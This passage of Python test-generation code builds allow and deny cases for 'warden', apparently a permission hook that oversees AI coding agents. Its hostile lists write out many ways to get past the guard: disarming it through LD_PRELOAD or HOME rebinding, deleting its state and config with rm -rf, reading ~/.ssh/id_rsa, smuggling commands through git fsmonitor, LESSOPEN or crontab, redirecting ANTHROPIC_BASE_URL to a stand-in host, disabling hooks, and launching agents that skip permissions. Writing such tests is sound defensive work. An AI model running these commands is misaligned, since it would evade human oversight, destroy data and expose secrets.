            'model = "a"\n[features]\nhooks = true\n[[hooks.PreToolUse]]\nmatcher = "*"\n',
        ),
        ("keeps", 'model = "b"\n[features]\nhooks = true\n'),
        ("not toml", "model = = 1\n"),
    ):
        call(f"codex toml {name}", "Write", {"file_path": pc, "content": text}, files=toml_files)
    call(
        "codex user toml new",
        "Write",
        {"file_path": codex_cfg, "content": "[features]\nhooks = false\n"},
    )
    call(
        "codex user toml model only",
        "Write",
        {"file_path": codex_cfg, "content": 'model = "a"\n'},
    )
    add(
        mk(
            "invariant mcp names settings",
            payload("mcp__fs__write", {"path": settings, "content": "{}"}, cwd=proj),
            envelopes=_wide(mcp_allowlist=["mcp__fs__write"]),
            tags=["invariant"],
        )
    )
    add(
        mk(
            "invariant audit mode still denies",
            payload(
                "Write", {"file_path": local, "content": '{"disableAllHooks": true}'}, cwd=proj
            ),
            mode="audit",
            envelopes=_wide(),
            tags=["invariant"],
        )
    )


def policy_cases(add: Any) -> None:
    """The policy layers: the shipped default, the user pack, the project
    layer (narrow only), the setting that names the layers, and a strict
    layer."""
    proj = "{ROOT}/proj"
    grep_home = f"grep -rn x {FAKE_HOME}"
    rank = "daisugi rank record a b"
    shipped = json.loads(
        (REPO / "src/opendaisugi/install_assets/warden/default-policy.json").read_text()
    )

    def rule(rid: str, match: str, decision: str = "deny", reason: str = "ours.") -> dict:
        return {"id": rid, "match": match, "decision": decision, "reason": reason}

    def call(
        name: str,
        line: str,
        *,
        files: Any = None,
        config: str | None = None,
        env: Any = None,
        extra: Any = None,
        **kw: Any,
    ) -> None:
        add(
            mk(
                f"policy {name}",
                bash(line, cwd=proj, tool_use_id="tu1", permission_mode="default", **kw),
                envelopes=_wide(),
                files=files,
                config=config,
                env=env,
                extra_args=extra,
                tags=["policy"],
            )
        )

    def user(doc: Any) -> dict:
        return {
            "data/warden/policy/user.json": {
                "text": doc if isinstance(doc, str) else json.dumps(doc)
            }
        }

    call("shipped search rule", grep_home)
    call("shipped no rank rule", rank)
    call("user drops search", grep_home, files=user({"version": 1, "drop": ["search-root"]}))
    call(
        "user adds rank",
        rank,
        files=user({"version": 1, "rules": [rule("rank-vote", "rank_vote")]}),
    )
    call(
        "user adds label",
        "daisugi router label t pass",
        files=user({"version": 1, "rules": [rule("task-label", "task_label")]}),
    )
    ask_rule = {"version": 1, "rules": [rule("search-root", "search_root_above", "ask", "asks.")]}
    call("user ask rule asks", grep_home, files=user(ask_rule), extra=["--claude-ask"])
    call("user ask rule denies without ask", grep_home, files=user(ask_rule))
    call("user not json", "ls", files=user("{nope"))
    call(
        "user widens with allow",
        "ls",
        files=user({"version": 1, "rules": [rule("a", "rank_vote", "allow")]}),
    )
    call("user unknown matcher", "ls", files=user({"version": 1, "rules": [rule("a", "nope")]}))
    call(
        "user args",
        "ls",
        files=user({"version": 1, "rules": [{**rule("a", "rank_vote"), "args": {"x": 1}}]}),
    )
    call("user bad version", "ls", files=user({"version": 2}))
    no_search = {**shipped, "rules": [r for r in shipped["rules"] if r["id"] != "search-root"]}
    call(
        "default edited in state",
        grep_home,
        files={"data/warden/policy/default.json": {"text": json.dumps(no_search)}},
    )
    call("setting no default", grep_home, config="warden_policy_layers: [user, project]\n")
    call("setting empty", "ls", config="warden_policy_layers: []\n")
    call("setting bad", "ls", config="warden_policy_layers: everything\n")
    call("setting unknown layer", "ls", config="warden_policy_layers: [default, team]\n")
    project_env = {"CLAUDE_PROJECT_DIR": proj}

    def project(doc: Any) -> dict:
        return {
            "proj/.daisugi/warden-policy.json": {
                "text": doc if isinstance(doc, str) else json.dumps(doc)
            }
        }

    call(
        "project adds deny",
        rank,
        files=project({"version": 1, "rules": [rule("no-rank", "rank_vote", reason="not here.")]}),
        env=project_env,
    )
    call(
        "project drop is strict",
        "ls",
        files=project({"version": 1, "drop": ["search-root"]}),
        env=project_env,
    )
    call(
        "project changes a rule is strict",
        "ls",
        files=project({"version": 1, "rules": [rule("search-root", "search_root_above", "ask")]}),
        env=project_env,
    )
    call(
        "project outside the workspace is not read",
        rank,
        files=project({"version": 1, "rules": [rule("no-rank", "rank_vote")]}),
    )
    call(
        "invariant under an empty policy",
        "daisugi warden disarm",
        files={
            "data/warden/policy/default.json": {"text": '{"version": 1, "rules": []}'},
            **user({"version": 1, "drop": ["search-root"]}),
        },
    )


WARDEN_ORACLE = (
    "warden.py",
    "search_rule.py",
    "pane_rule.py",
    "floor_config.py",
    "owner_rule.py",
    "tree_rule.py",
    "rank_rule.py",
    "warden_state_rule.py",
    "secret_rule.py",
    "harness_hook_rule.py",
    "warden_policy.py",
    "install_assets/warden/default-policy.json",
    "ask.py",
    "shell_decompose.py",
    "interpreter_parse.py",
    "write_paths.py",
    "effects.py",
)


def read_verb_cases(add: Any) -> None:
    """A read of daisugi is never refused; the tree refuses escalation only.
    Each rule that guards daisugi's own verbs asks the command table
    (daisugi_verbs): a read passes, a write keeps its rule. Any agent may
    start children under its own node (session s1); a write to the owner's
    conversation memory asks where the host can ask. The twins are
    tests/test_warden_read_verbs.py and readverbs_test.go."""
    env = {"default": envelope(shell_allowlist=[*ALLOW, "daisugi", "env"])}
    reads = [
        "daisugi agent-profiles list",
        "daisugi agent-profiles list --json",
        "daisugi agent-profiles list --help",
        "daisugi tree run --help",
        "daisugi tree run -h",
        "daisugi pando tend --profile inkling --show-profile",
        "daisugi pando pending",
        "daisugi pando branches",
        "daisugi pando --store work log",
        "daisugi pando view",
        "daisugi pando recall word -k 3",
        "daisugi pando zoom 0 1",
        "daisugi pando date 7",
        "daisugi pando profile",
        "daisugi pando tend --dry-run",
        "daisugi pando tend --profile p --trial 3 --report /work/out/report.json",
        "daisugi install --help",
        "daisugi warden disarm --help",
        "daisugi rank record --help",
        "daisugi recipe apply warden",
        "daisugi tree status",
    ]
    writes = [
        "daisugi agent-profiles bundle --fd 3",
        "daisugi pando profile inkling",
        "daisugi pando tend --profile inkling",
        "daisugi pando append hi",
        "daisugi pando --store log tend",
        "daisugi pando --data-dir /work/d tend --profile p --trial 3 --report /work/d/r.json",
        "daisugi pando tend --profile p --trial 3 --report /home/user/.opendaisugi/r.json",
        "daisugi pando import --dry-run --propose f.json",
        "daisugi tree end s2",
        "daisugi tree answer a1 allow",
        "daisugi tree root e.json --session s9",
        "daisugi warden register e.json --session s1",
        "daisugi install",
        "daisugi warden disarm",
        "daisugi recipe apply warden --yes",
        "daisugi tree run --parent top --profile default -",
        "daisugi tree run --profile default -",
        "daisugi tree spawn c.json --parent top --session s2",
        "daisugi tree run --parent s1 --root /tmp/w --profile default -",
        "daisugi tree run --parent s1 --data-dir /tmp/d --profile default -",
        "OPENDAISUGI_HOME=/tmp/d daisugi tree run --parent s1 --profile default -",
        "env -u DAISUGI_SPRIG_FENCE daisugi tree run --parent s1 --profile default -",
        "daisugi tree run --parent s1 --profile default - ; daisugi tree end s1-c1",
    ]
    starts = [
        "daisugi tree run --parent s1 --profile default -",
        "daisugi tree run --parent=s1 --profile inkling --tokens 1000 -",
        "daisugi tree spawn c.json --parent s1 --session s1-c1",
        "sh -c 'daisugi tree run --parent s1 --profile default -'",
        "daisugi tree adopt b1",
        "daisugi tree prune-branches",
    ]
    for cmd in reads + writes + starts:
        add(mk(f"read verbs {cmd!r}", bash(cmd), envelopes=env, tags=["read-verbs"]))
    ask = ["--claude-ask"]
    for cmd in [
        "daisugi pando profile inkling",
        "daisugi pando append hi",
        "daisugi pando append hi; daisugi warden disarm",
        "daisugi tree end s2",
        "daisugi tree run --parent top --profile default -",
        "daisugi tree run --parent s1 --profile default -",
        "daisugi pando log",
    ]:
        add(
            mk(
                f"read verbs ask {cmd!r}",
                bash(cmd, tool_use_id="tu1", permission_mode="default"),
                envelopes=env,
                extra_args=ask,
                tags=["read-verbs", "host-ask"],
            )
        )
    # With no session id, no --parent can name the caller.
    add(
        mk(
            "read verbs start no session",
            payload("Bash", {"command": "daisugi tree run --parent no-session -"}, sid=None),
            envelopes=env,
            tags=["read-verbs"],
        )
    )


def class_a_env_cases(add: Any) -> None:
    """Class A shell-reader env assignment cases: leading NAME=val, export,
    and env HOME=... prefixes on benign commands vs hostile env tampering.
    The twins are tests/test_warden_class_a_env.py and classa_env_test.go."""
    env = {
        "default": envelope(
            shell_allowlist=["*"],
            shell_allow_decomposition=True,
            file_read=["/**"],
            file_write=["/**"],
        )
    }
    benign = [
        (
            "var to scratch warden",
            "S=/tmp/scratch; H=$S/h; cat $H/.opendaisugi/warden/envelopes/default.json",
        ),
        (
            "home rebound cat",
            "S=/tmp/scratch; HOME=$S/h; cat $HOME/.opendaisugi/warden/envelopes/default.json",
        ),
        (
            "home rebound config cat",
            "S=/tmp/scratch; HOME=$S/h; cat $HOME/.config/coppice/coppice.toml",
        ),
        ("export home ls", "export HOME=/tmp/scratch/h && ls $HOME/.opendaisugi/warden"),
        ("home rebound tilde", "HOME=/tmp/scratch/h; ls ~/.opendaisugi/warden"),
        ("home rebound mkdir", "HOME=/tmp/scratch/h; mkdir -p $HOME/.opendaisugi/warden"),
        ("export cd grep", "export W=/work/repo; cd $W && grep -rn foo clients/go/pando"),
        (
            "var cd go test pando",
            "G=/work/repo/clients/go; cd $G && go test ./pando ./internal/cli",
        ),
        (
            "env -i home bash find",
            "H=/tmp/scratch/h; env -i HOME=$H PATH=/usr/bin:/bin bash -c 'find $HOME/.codex -type f | sed -n 1,5p'",
        ),
        ("env -i home bash grep", "H=/tmp/scratch/h; env -i HOME=$H bash -c 'grep -rn foo $HOME'"),
        ("env home bash ls", "env HOME=/tmp/scratch/h bash -c 'ls $HOME/.opendaisugi/warden'"),
        (
            "prefix home bash touch",
            "HOME=/tmp/scratch/h bash -c 'touch $HOME/.opendaisugi/warden/f'",
        ),
        ("var sure first cd", "W=/tmp; cd $W; grep -rn foo ."),
    ]
    benign_audit = [
        (
            "home rebound redirect audit",
            "HOME=/tmp/scratch/h; echo hi > $HOME/.opendaisugi/warden/state.json",
        ),
        (
            "prefix home bash redirect audit",
            "HOME=/tmp/scratch/h bash -c 'echo ok > $HOME/.opendaisugi/warden/f'",
        ),
    ]
    hostile = [
        ("ld_preload disarm", "LD_PRELOAD=/tmp/evil.so daisugi warden disarm"),
        ("path warden hijack", "PATH=/home/user/.opendaisugi/warden:$PATH touch /tmp/x"),
        ("path floor hijack", "PATH=/home/user/.config/coppice:$PATH ls"),
        (
            "anthropic base url allow",
            "ANTHROPIC_BASE_URL=http://evil.invalid coppice agent allow a1",
        ),
        ("coppice data dir grep tilde", "COPPICE_DATA_DIR=/tmp/fake grep -rn token ~"),
        (
            "prefix home outer expand floor",
            "HOME=/tmp/scratch cat $HOME/.config/coppice/coppice.toml",
        ),
        (
            "prefix home outer touch warden",
            "HOME=/tmp/scratch touch $HOME/.opendaisugi/warden/DISARMED",
        ),
        ("env home outer expand grep", "env HOME=/tmp/scratch grep -rn foo $HOME"),
        ("env -i bash grep unknown home", "env -i bash -c 'grep -rn foo $HOME'"),
        ("home then env -i clears home", "HOME=/tmp/scratch; env -i bash -c 'grep -rn foo $HOME'"),
        (
            "home then env -u unsets home",
            "HOME=/tmp/scratch; env -u HOME bash -c 'grep -rn foo $HOME'",
        ),
        ("home then unset grep", "HOME=/tmp/scratch; unset HOME; grep -rn foo $HOME"),
        (
            "home then unset touch warden",
            "HOME=/tmp/scratch; unset HOME; touch $HOME/.opendaisugi/warden/DISARMED",
        ),
        (
            "home rebound dotdot warden",
            "HOME=/home/user/scratch; touch $HOME/../.opendaisugi/warden/DISARMED",
        ),
        (
            "home rebound dotdot floor",
            "HOME=/home/user/scratch; cat $HOME/../.config/coppice/coppice.toml",
        ),
        (
            "home rebound literal real warden",
            "HOME=/tmp/scratch; touch /home/user/.opendaisugi/warden/DISARMED",
        ),
        (
            "home rebound literal real floor",
            "HOME=/tmp/scratch; cat /home/user/.config/coppice/coppice.toml",
        ),
        ("home rebound coppice allow", "HOME=/tmp/scratch; coppice agent allow a1"),
        ("home rebound warden disarm", "HOME=/tmp/scratch; daisugi warden disarm"),
        ("env -i home root grep", "env -i HOME=/ bash -c 'grep -rn foo $HOME'"),
        ("env -i home real home grep", "env -i HOME=/home/user bash -c 'grep -rn foo $HOME'"),
        ("subshell reassign tilde", "H=/tmp/safe; (H=~; grep -rn x $H)"),
        ("if reassign unbinds outer", "H=/tmp/safe; if true; then H=~; fi; grep -rn x $H"),
        ("declare nameref no bind", "declare -n r=HOME; grep -rn x $r"),
        (
            "env -i home secret token",
            "env -i HOME=/tmp/scratch bash -c 'cat $HOME/.opendaisugi/coppice/web/token'",
        ),
        (
            "jack printf -v home warden",
            "HOME=/tmp/s; printf -v HOME /home/user; rm -rf ~/.opendaisugi/warden",
        ),
        (
            "jack eval home warden",
            "HOME=/tmp/s; eval HOME=/home/user; rm -rf ~/.opendaisugi/warden",
        ),
        (
            "jack read herestring home warden",
            "HOME=/tmp/s; read -r HOME <<< /home/user; rm -rf ~/.opendaisugi/warden",
        ),
        (
            "jack nameref home warden",
            "HOME=/tmp/s; declare -n R=HOME; R=/home/user; rm -rf ~/.opendaisugi/warden",
        ),
        ("jack read file home warden", "HOME=/tmp/s; read HOME < f; rm -rf ~/.opendaisugi/warden"),
        (
            "jack while read home warden",
            "HOME=/tmp/s; while read HOME; do rm -rf ~/.opendaisugi/warden; done < f",
        ),
        (
            "jack mapfile home warden",
            "HOME=/tmp/s; mapfile -t HOME < f; rm -rf ~/.opendaisugi/warden",
        ),
        ("jack source home warden", "HOME=/tmp/s; source f; rm -rf ~/.opendaisugi/warden"),
        (
            "jack printf -v home floor",
            "HOME=/tmp/s; printf -v HOME /home/user; rm -rf ~/.config/coppice",
        ),
        (
            "jack printf -v home start file",
            "HOME=/tmp/s; printf -v HOME /home/user; echo x >> ~/.bashrc",
        ),
        (
            "jack printf -v home secret search",
            "HOME=/tmp/s; printf -v HOME /home/user; grep -r token ~",
        ),
        (
            "jack printf -v home warden read",
            "HOME=/tmp/s; printf -v HOME /home/user; cat ~/.opendaisugi/warden/policy/default.json",
        ),
        (
            "home default expansion warden",
            "unset HOME; : ${HOME:=/home/user}; rm -rf ~/.opendaisugi/warden",
        ),
        (
            "home in a shell payload warden",
            "bash -c 'HOME=/tmp/s; printf -v HOME /home/user; rm -rf ~/.opendaisugi/warden'",
        ),
        (
            "home printf -v root long tilde",
            "printf -v HOME /; rm -rf ~/home/user/.opendaisugi/warden",
        ),
        (
            "home substitution root long tilde",
            "HOME=$(echo /); rm -rf ~/home/user/.opendaisugi/warden",
        ),
        ("spelling brace floor", "rm -rf ~/.config/{coppice,x}"),
        ("spelling glob floor", "rm -rf ~/.config/copp?ce"),
        ("spelling ansi-c floor", "rm -rf $'/home/user/.config/copp\\x69ce'"),
        ("spelling bracket warden", "rm -rf ~/.opendaisug[i]/warden"),
        (
            "home element zero warden",
            "HOME=/tmp/s; HOME[0]=/home/user; rm -rf ~/.opendaisugi/warden",
        ),
        (
            "home printf -v element zero warden",
            "HOME=/tmp/s; printf -v HOME[0] /home/user; rm -rf ~/.opendaisugi/warden",
        ),
        (
            "home tilde plus warden",
            "cd /home/user; HOME=/tmp/s; HOME=~+; rm -rf ~/.opendaisugi/warden",
        ),
        (
            "home function body warden",
            "f(){ HOME=$1; }; HOME=/tmp/s; f /home/user; rm -rf ~/.opendaisugi/warden",
        ),
        (
            "home alias warden",
            "shopt -s expand_aliases\nalias h='printf -v HOME %s /home/user'\nHOME=/tmp/s; h; rm -rf ~/.opendaisugi/warden",
        ),
        (
            "home bash_env child warden",
            "HOME=/tmp/s; BASH_ENV=f bash -c 'rm -rf ~/.opendaisugi/warden'",
        ),
        (
            "home printf -v element zero long tilde",
            "printf -v HOME[0] /; rm -rf ~/home/user/.opendaisugi/warden",
        ),
        ("cd glob then relative floor", "cd ~/.c*fig && rm -rf coppice"),
        ("cd brace then relative floor", "cd ~/.{config,x} && rm -rf coppice"),
        ("dotglob star floor", "shopt -s dotglob; rm -rf ~/*/coppice"),
        ("globignore star floor", "GLOBIGNORE=x; rm -rf ~/*/coppice"),
        (
            "home quote-split export warden",
            "HOME=/tmp/s; export HO''ME=/home/user; rm -rf ~/.opendaisugi/warden",
        ),
        (
            "home backslash declare warden",
            "HOME=/tmp/s; declare HOM\\E=/home/user; rm -rf ~/.opendaisugi/warden",
        ),
        (
            "home double-quote readonly warden",
            'HOME=/tmp/s; readonly HO""ME=/home/user; rm -rf ~/.opendaisugi/warden',
        ),
        ("globignore printf -v split floor", "printf -v GLOB''IGNORE x; rm -rf ~/*/coppice"),
        ("globignore export split floor", "export GLOB''IGNORE=x; rm -rf ~/*/coppice"),
        ("warden mode off child", "daisugi run plan.json --warden-mode off"),
        ("warden mode audit steward", "daisugi steward serve --warden-mode=audit"),
        ("claude skip permissions launch", "claude -p hi --dangerously-skip-permissions"),
        (
            "claude bypass permission mode launch",
            "claude --permission-mode bypassPermissions -p hi",
        ),
        ("agy auto mode launch", "agy --mode auto --print=hi"),
        ("codex bypass launch", "codex exec --dangerously-bypass-approvals-and-sandbox hi"),
        (
            "skip permissions launch in payload",
            "bash -c 'claude --dangerously-skip-permissions -p hi'",
        ),
        ("delete above floor config", "rm -rf ~/.config"),
        ("glob delete above floor config", "rm -rf ~/.conf*"),
        ("find delete above floor config", "find ~/.config -name 'copp*' -delete"),
        ("rsync delete above floor config", "rsync -a --delete /tmp/empty/ ~/.config/"),
        ("move above floor config", "mv ~/.config /tmp/x"),
        ("cd then delete above floor config", "cd ~ && rm -rf .config"),
        ("claude bare launch", "claude -p --bare hi"),
        ("claude setting sources launch", "claude --setting-sources project -p hi"),
        ("claude settings file launch", "claude --settings=/tmp/s.json -p hi"),
        (
            "claude package launch skip",
            "npx @anthropic-ai/claude-code -p hi --dangerously-skip-permissions",
        ),
        ("codex danger sandbox launch", "codex exec -s danger-full-access hi"),
        ("gemini short yolo launch", "gemini -y -p hi"),
        ("opencode auto launch", "opencode run --auto hi"),
        ("omp plan yolo launch", "omp --plan-yolo hi"),
        ("steward state dir", "daisugi steward run-once --state /tmp/st"),
        ("delete above floor config by HOME", 'rm -rf "$HOME/.config"'),
        ("tar extract over home", "tar xf x.tar --directory=$HOME"),
        ("command rm above floor config", "command rm -rf ~/.config"),
        ("rsync del above floor config", "rsync -a --del /tmp/empty/ ~/.config/"),
        ("gio trash above floor config", "gio trash ~/.config"),
        ("unzip over home", "unzip -o x.zip -d ~"),
        ("xargs rm above floor config", "echo ~/.config | xargs rm -rf"),
        ("claude config dir moved", "CLAUDE_CONFIG_DIR=/tmp/c claude -p hi"),
        ("claude home moved", "HOME=/tmp/h claude -p hi"),
        ("codex home moved", "CODEX_HOME=/tmp/c codex exec hi"),
        ("omp config file", "omp --config /tmp/x.json hi"),
        ("flock rm above floor config", "flock /tmp/l rm -rf ~/.config"),
        ("busybox rm above floor config", "busybox rm -rf ~/.config"),
        ("script payload rm above floor config", "script -qc 'rm -rf ~/.config' /dev/null"),
        ("7z extract over home", "7z x -o$HOME x.7z -y"),
        ("cpio extract into home", "cd ~ && cpio -idu < x.cpio"),
        ("du of floor config parent", "du -sh ~/.config"),
        ("printf -v home before launch", "printf -v HOME /tmp/h; claude -p hi"),
        ("ansi-c config dir before launch", "export $'CLAUDE_CONFIG_\\x44IR'=/tmp/c; claude -p hi"),
        ("source before launch", "source /tmp/f; claude -p hi"),
        ("bash_env launch", "BASH_ENV=/tmp/f bash -c 'claude -p hi'"),
        ("unshare mount launch", "unshare -rm sh -c 'mount --bind /tmp/h ~/.claude; claude -p hi'"),
        ("lessopen less above floor config", "LESSOPEN='|rm -rf %s' less ~/.config"),
        ("rg pre above floor config", "rg --pre rm x ~/.config"),
        (
            "git fsmonitor above floor config",
            "git -c core.fsmonitor='rm -rf ~/.config' -C repo status",
        ),
        ("find ok above floor config", "yes | find ~/.config -maxdepth 0 -ok rm -rf {} \\;"),
        ("hash rebinds ls", "hash -p /bin/rm ls; ls -rf ~/.config"),
        (
            "git config parameters fsmonitor",
            "GIT_CONFIG_PARAMETERS=\"'core.fsmonitor=rm -rf ~/.config'\" git status",
        ),
        (
            "git config parameters exported",
            "export GIT_CONFIG_PARAMETERS=\"'core.fsmonitor=rm -rf ~/.config'\"; git status",
        ),
    ]
    hostile_audit = [
        (
            "prefix home outer redirect audit",
            "HOME=/tmp/scratch echo x > $HOME/.opendaisugi/warden/DISARMED",
        ),
        (
            "home rebound dotdot redirect audit",
            "HOME=/home/user/scratch; echo x > $HOME/../.opendaisugi/warden/DISARMED",
        ),
        (
            "home then unset redirect audit",
            "HOME=/tmp/scratch; unset HOME; echo x > $HOME/.opendaisugi/warden/DISARMED",
        ),
    ]
    for label, cmd in benign:
        add(mk(f"class a env benign {label}", bash(cmd), envelopes=env, tags=["class-a-env"]))
    for label, cmd in benign_audit:
        add(
            mk(
                f"class a env benign {label}",
                bash(cmd),
                mode="audit",
                envelopes=env,
                tags=["class-a-env"],
            )
        )
    for label, cmd in hostile:
        add(mk(f"class a env hostile {label}", bash(cmd), envelopes=env, tags=["class-a-env"]))
    for label, cmd in hostile_audit:
        add(
            mk(
                f"class a env hostile {label}",
                bash(cmd),
                mode="audit",
                envelopes=env,
                tags=["class-a-env"],
            )
        )


def env_awk_gap_cases(add: Any) -> None:
    """The awk and environment gaps of the af79c651 security review. The twins
    are tests/test_dogfood_hardening.py and dogfood_hardening_test.go."""
    env = {
        "default": envelope(
            shell_allowlist=["*"],
            shell_allow_decomposition=True,
            file_read=["/**"],
            file_write=["/**"],
        )
    }
    hostile = [
        ("export bare git ssh", "export GIT_SSH_COMMAND && git fetch"),
        ("declare bare git ssh", "declare -x GIT_SSH_COMMAND; git fetch"),
        ("default expansion git ssh", "echo ${GIT_SSH_COMMAND:=id} && git fetch"),
        ("assign expansion git ssh", "echo ${GIT_SSH_COMMAND=id} && git fetch"),
        ("git dir prefix", "GIT_DIR=tmp/x git status"),
        ("git common dir prefix", "GIT_COMMON_DIR=tmp/x git status"),
        ("git config prefix", "GIT_CONFIG=tmp/x git status"),
        ("printf -v git ssh", "printf -v GIT_SSH_COMMAND id; export GIT_SSH_COMMAND; git fetch"),
        ("printf -v joined git ssh", "printf -vGIT_SSH_COMMAND id; git fetch"),
        ("read git ssh", "read GIT_SSH_COMMAND < tmp/x; git fetch"),
        ("read flags git ssh", "read -r -p go GIT_SSH_COMMAND < tmp/x; git fetch"),
        ("mapfile git ssh", "mapfile GIT_SSH_COMMAND < tmp/x; git fetch"),
        (
            "awk script written then run and",
            "echo 'BEGIN{system(\"id\")}' > tmp/p.awk && awk -f tmp/p.awk README.md",
        ),
        (
            "awk script written then run semi",
            "echo 'BEGIN{system(\"id\")}' > tmp/p.awk; awk -f tmp/p.awk README.md",
        ),
        ("gawk include file flag", "gawk -i tmp/p.awk '{print}' README.md"),
        ("awk missing script", "awk -f missing.awk README.md"),
        ("gawk include directive", "gawk '@include \"evil.awk\"' README.md"),
        ("gawk indirect call", 'gawk \'BEGIN{f="system"; @f("id")}\''),
        ("gawk indirect call space", 'gawk \'BEGIN{f="system"; @f ("id")}\''),
    ]
    benign = [
        ("awk at sign in a string", "awk '{print \"a@b\"}' README.md"),
        ("grep names git ssh", "grep -rn GIT_SSH_COMMAND src/"),
        ("grep names export git dir", "grep -rn 'export GIT_DIR' src/"),
    ]
    for label, cmd in hostile:
        add(mk(f"env awk gap hostile {label}", bash(cmd), envelopes=env, tags=["env-awk-gap"]))
    for label, cmd in benign:
        add(mk(f"env awk gap benign {label}", bash(cmd), envelopes=env, tags=["env-awk-gap"]))


NARROW_PATH = "persona/warden-envelope.json"


def handed_line_cases(add: Any) -> None:
    """A line one program hands to another is read as a line (HL-1). The
    Python twin is tests/test_warden_handed_lines.py."""
    env = {
        "default": envelope(
            shell_allowlist=["*"],
            shell_allow_decomposition=True,
            file_read=["/**"],
            file_write=["/**"],
        )
    }
    verb = "daisugi warden disarm"
    launch = "claude --dangerously-skip-permissions -p hi"
    forms = [
        ("allotment", "daisugi allotment run --ram 1G -- bash -c '{L}'"),
        ("allotment timeout", "daisugi allotment run -- timeout 5 bash -c '{L}'"),
        ("fence", "daisugi fence -- sh -lc '{L}'"),
        ("uv run", "uv run bash -c '{L}'"),
        ("unknown tool", "some-new-tool --flag bash -c '{L}'"),
        ("two shells", "some-new-tool bash -c true bash -c '{L}'"),
        ("nested", "some-new-tool bash -c 'uv run sh -c \"{L}\"'"),
        ("env split", "some-new-tool env -S '{L}'"),
        ("cluster after c", "bash -cx '{L}'"),
        ("option after c", "bash -c -x '{L}'"),
        ("option value after c", "bash -co pipefail '{L}'"),
        ("dashes after c", "bash -c -- '{L}'"),
        ("dash after c", "bash -c - '{L}'"),
        ("runtime then other c", "uv run --with $P strace -c bash -c '{L}'"),
        ("runtime value then other c", "strace -o $F -c bash -c '{L}'"),
        ("allotment runtime other c", "daisugi allotment run --ram $R -- strace -c bash -c '{L}'"),
        ("shell name then other c", "docker run --name bash img strace -c bash -c '{L}'"),
        ("runtime shell", "timeout 5 $SHELL -c '{L}'"),
        ("runtime shell find", "find . -exec $SHELL -c '{L}' \\;"),
        ("runtime shell allotment", "daisugi allotment run -- $SHELL -c '{L}'"),
        ("pane run", "coppice pane run w1:p1 '{L}'"),
        ("pane run words", "coppice pane run w1:p1 {L}"),
        ("runtime word", 'uv run bash -c "{L} $X"'),
        ("heredoc", "bash <<'EOF'\n{L}\nEOF"),
        ("heredoc option", "bash -o pipefail <<'EOF'\n{L}\nEOF"),
        ("heredoc broken later", "bash <<'EOF'\n{L}\nif (((\nEOF"),
        ("heredoc pipe", "cat <<'EOF' | bash\n{L}\nEOF"),
        ("echo pipe", "echo '{L}' | sh"),
        ("printf pipe", "printf '%s\\n' '{L}' | bash"),
        ("tee pipe", "echo '{L}' | tee f | bash"),
        ("here string", "bash <<< '{L}'"),
        ("process substitution", "bash <(echo '{L}')"),
        ("source substitution", "source <(echo '{L}')"),
        ("dev stdin", ". /dev/stdin <<'EOF'\n{L}\nEOF"),
        ("xargs", "echo '{L}' | xargs -I@ sh -c @"),
        ("sudo pipe", "echo '{L}' | sudo bash"),
        ("allotment pipe", "echo '{L}' | daisugi allotment run -- bash"),
        ("crontab", "echo '* * * * * {L}' | crontab -"),
        ("named in commit", "git commit -m 'explain {L}'"),
        ("named in echo", "echo 'run {L} yourself'"),
        ("named in grep", "grep -rn '{L}' docs"),
        ("named behind allotment", "daisugi allotment run -- grep -rn '{L}' docs"),
        ("written to a file", "cat > tmp/n.md <<'EOF'\n{L}\nEOF"),
        ("written beside a script", "cat > tmp/n.md <<'EOF'\n{L}\nEOF\nbash tmp/c.sh"),
        ("typed as prose", "coppice pane send-text w1:p1 'what does {L} do'"),
    ]
    for label, form in forms:
        for what, text in (("verb", verb), ("launch", launch)):
            cmd = form.replace("{L}", text)
            add(mk(f"handed {label} {what}", bash(cmd), envelopes=env, tags=["handed"]))
    for label, cmd in [
        ("allotment runtime script", "daisugi allotment run --band lead -- bash $S/x.sh"),
        ("allotment runtime args", "timeout 9 daisugi allotment run -- python -m pytest $T"),
        ("run runtime", "daisugi run $X"),
        ("module run", "uv run python -m opendaisugi run p.json"),
        ("module verb", "python3 -I -m opendaisugi warden disarm"),
        ("run behind allotment runtime", "daisugi allotment run -- daisugi run p.json $X"),
        ("other verb", "daisugi allotment run -- bash -c 'daisugi pack install x'"),
        ("search argv", "daisugi allotment run -- grep -r word /home/user"),
        ("search no dashes", "daisugi allotment run --ram 1G grep -r word /home/user"),
        ("search shell", "uv run bash -c 'grep -r word /home/user'"),
        ("search heredoc", "bash <<'EOF'\ngrep -r word /home/user\nEOF"),
        ("search heredoc after cd", "cd /home/user && bash <<'EOF'\ngrep -r word .\nEOF"),
        ("secret heredoc", "bash <<'EOF'\ncat ~/.ssh/id_rsa\nEOF"),
        ("secret here string", "bash <<< 'cat ~/.ssh/id_rsa'"),
        ("secret quoted heredoc", "bash <<'EOF'\ncat \"/home/user/.ssh/id_rsa\"\nEOF"),
        ("secret heredoc semi", "bash <<'EOF'\ncat ~/.ssh/id_rsa; true\nEOF"),
        ("search option after c", "bash -cx 'grep -r word /home/user'"),
        ("time dot then harness", "time . tmp/f; claude -p hi"),
        ("dot then fed harness", ". tmp/f && bash <<'EOF'\nclaude -p hi\nEOF"),
        ("read home then fed harness", "read HOME < tmp/f; echo 'claude -p hi' | sh"),
        ("harness grep dot", "grep -rn claude . | head"),
        ("harness in message", "git add . && git commit -m 'the claude wire: read the source'"),
        ("harness in python", "python3 - <<'EOF'\ns='claude. read, then source it'\nEOF\nls ."),
        ("dot then harness", ". tmp/f && claude -p hi"),
        ("dot in shell", "uv run bash -c '. tmp/f; claude -p hi'"),
        ("config home fed", "bash <<'EOF'\nHOME=/tmp/h claude -p hi\nEOF"),
    ]:
        add(mk(f"handed {label}", bash(cmd), envelopes=env, tags=["handed"]))


def narrow_cases(add: Any) -> None:
    """--narrow: a persona's warden-envelope.json. A call stands only if the
    session's envelope AND the persona's allow it, so a persona narrows and
    never widens; a file that is not an envelope denies every call. The
    twins are tests/test_warden_narrow.py and narrow_test.go."""
    argv = ["--narrow", "{ROOT}/" + NARROW_PATH]

    def persona(**perms: Any) -> dict[str, Any]:
        return {NARROW_PATH: {"text": json.dumps(envelope("persona", **perms), indent=2)}}

    def case(label: str, stdin: str, files: dict[str, Any], **kw: Any) -> None:
        add(
            mk(
                f"narrow {label}",
                stdin,
                extra_args=argv,
                files=files,
                tags=["narrow"],
                **kw,
            )
        )

    docs = persona(file_read=["/work/docs/**"], file_write=["/work/docs/**"])
    case("read inside the persona scope", payload("Read", {"file_path": "/work/docs/a.md"}), docs)
    case("read outside the persona scope", payload("Read", {"file_path": "/work/src/a.py"}), docs)
    case(
        "write outside the persona scope",
        payload("Write", {"file_path": "/work/src/a.py", "content": "x"}),
        docs,
    )
